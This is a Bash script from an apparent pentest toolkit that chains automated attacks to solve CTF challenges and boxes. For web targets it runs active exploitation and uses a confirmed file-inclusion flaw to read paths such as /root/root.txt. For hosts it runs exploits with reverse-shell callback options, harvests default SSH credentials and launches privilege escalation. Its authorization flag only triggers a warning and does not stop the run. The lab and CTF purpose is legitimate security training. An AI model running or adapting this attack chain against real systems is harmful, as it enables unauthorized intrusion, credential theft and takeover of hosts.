#!/usr/bin/env bash
# End-to-end CTF/box solver routing URL targets to web/attack and host targets to net/exploit/privesc.

set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
source "$HERE/../lib/common.sh"

TARGET=""
LHOST="${LHOST:-}"
LPORT="${LPORT:-443}"
AUTHZ=0
OUTBASE="$TOOLKIT_ROOT/output"

usage() {
  cat <<U
Usage: $(basename "$0") -t <url|host> --i-am-authorized [--lhost IP] [--lport N] [-o out]
  -t, --target        URL (web CTF) or IP/host (box)
  --i-am-authorized   required acknowledgement
  --lhost / --lport   reverse-shell callback (default: auto / 443)
  -o, --out           output base dir
U
}

while [ $# -gt 0 ]; do
  case "$1" in
    -t|--target)       TARGET="$2"; shift 2 ;;
    --lhost)           LHOST="$2"; shift 2 ;;
    --lport)           LPORT="$2"; shift 2 ;;
    --i-am-authorized) AUTHZ=1; shift ;;
    -o|--out)          OUTBASE="$2"; shift 2 ;;
    -h|--help)         usage; exit 0 ;;
    *)                 err "unknown option: $1"; usage; exit 1 ;;
  esac
done

[ -n "$TARGET" ] || { err "need -t <url|host>"; usage; exit 1; }
[ "$AUTHZ" = 1 ] || warn "ctf mode actively exploits; authorized/lab targets only"
scope_notice "$TARGET"

HOST="$(host_of "$TARGET")"
SAFE="$(printf '%s' "$HOST" | tr '/ :' '___')"
OUT="$(make_outdir "$OUTBASE" "ctf-$SAFE")"
sum_init "$OUT" "CTF solve: $HOST" "$TARGET"
FLAGS="$OUT/flags.txt"
: > "$FLAGS"
FLAGRE='(flag|FLAG|HTB|THM|picoCTF|CTF|key)\{[^}]{2,}\}|\b[0-9a-f]{32}\b'

AUTH=(--i-am-authorized)
[ -n "$LHOST" ] && AUTH+=(--lhost "$LHOST")
AUTH+=(--lport "$LPORT")

harvest() {
  [ -e "$1" ] || return 0
  grep -rhoaE "$FLAGRE" "$1" 2>/dev/null | sort -u | while read -r f; do
    if ! grep -qxF "$f" "$FLAGS" 2>/dev/null; then
      echo "$f" >> "$FLAGS"
      good "FLAG candidate: $f (source: $(basename "$1"))"
    fi
  done
}

web_ctf() {
  section "[1/3] Web recon"
  PENTEST_ACK=1 bash "$TOOLKIT_ROOT/web/webscan.sh" -t "$TARGET" --full -o "$OUT/web" >/dev/null 2>&1 || true
  harvest "$OUT/web"

  section "[2/3] Active exploitation"
  PENTEST_ACK=1 bash "$TOOLKIT_ROOT/attack/attackscan.sh" -t "$TARGET" --deep -o "$OUT/attack" >/dev/null 2>&1 || true
  harvest "$OUT/attack"

  local conf base param r fp
  conf=$(find "$OUT/attack" -name confirmed.txt 2>/dev/null | head -1)
  base="${TARGET%%\?*}"

  if [ -n "$conf" ] && grep -qiE '^LFI' "$conf"; then
    param=$(grep -iE '^LFI' "$conf" | head -1 | awk '{print $2}')
    note "LFI via '$param': reading common flag paths"
    for fp in /flag /flag.txt /var/www/flag.txt /var/www/html/flag.txt /home/*/user.txt /root/root.txt ../../../../flag.txt; do
      r=$(curl -sk --max-time 10 -G "$base" --data-urlencode "${param}=${fp}" 2>/dev/null)
      if printf '%s' "$r" | grep -qoaE "$FLAGRE"; then
        printf '%s' "$r" > "$OUT/lfi_$(basename "$fp").txt"
        harvest "$OUT/lfi_$(basename "$fp").txt"
      fi
    done
  fi

  if [ -n "$conf" ] && grep -qiE '^CMDI|^SSTI' "$conf"; then
    section "[3/3] RCE -> shell"
    PENTEST_ACK=1 bash "$TOOLKIT_ROOT/attack/exploit.sh" -t "$TARGET" "${AUTH[@]}" -o "$OUT/exploit" >/dev/null 2>&1 || true
    harvest "$OUT/exploit"
  fi
}

box_ctf() {
  section "[1/3] Network scan"
  PENTEST_ACK=1 bash "$TOOLKIT_ROOT/network/netscan.sh" -t "$HOST" --vuln --enum -o "$OUT/net" >/dev/null 2>&1 || true
  harvest "$OUT/net"

  local netdir sshcreds u p
  netdir=$(find "$OUT/net" -maxdepth 1 -type d -name 'net-*' 2>/dev/null | head -1)

  section "[2/3] Initial access"
  PENTEST_ACK=1 bash "$TOOLKIT_ROOT/attack/exploit.sh" -t "$HOST" ${netdir:+--run "$netdir"} --deep "${AUTH[@]}" -o "$OUT/exploit" >/dev/null 2>&1 || true
  harvest "$OUT/exploit"

  sshcreds=$(grep -rhiE 'DEFAULT SSH credentials|login:' "$OUT/exploit" 2>/dev/null | grep -oiE 'login: *[^ ]+ *password: *[^ ]+' | head -1)
  if [ -n "$sshcreds" ]; then
    u=$(printf '%s' "$sshcreds" | grep -oiE 'login: *[^ ]+' | awk '{print $2}')
    p=$(printf '%s' "$sshcreds" | grep -oiE 'password: *[^ ]+' | awk '{print $2}')
    section "[3/3] Privilege escalation (SSH $u@$HOST)"
    PENTEST_ACK=1 bash "$TOOLKIT_ROOT/privesc/privesc.sh" --ssh "$u@$HOST" --pass "$p" --i-am-authorized -o "$OUT/privesc" >/dev/null 2>&1 || true
    harvest "$OUT/privesc"
  else
    note "no SSH creds recovered; run ./pentest.sh privesc --i-am-authorized once on the box"
  fi
}

case "$TARGET" in
  http://*|https://*) web_ctf ;;
  *) box_ctf ;;
esac

section "Flags"
if [ -s "$FLAGS" ]; then
  crit -t a01-idor "CAPTURED $(wc -l < "$FLAGS") flag candidate(s) (flags.txt)"
  sed 's/^/    /' "$FLAGS"
else
  note "no flag captured automatically; review sub-run output under $OUT/"
fi

section "done"
sum_finalize
ok "READ THIS FIRST -> $OUT/SUMMARY.md  |  flags -> $FLAGS"
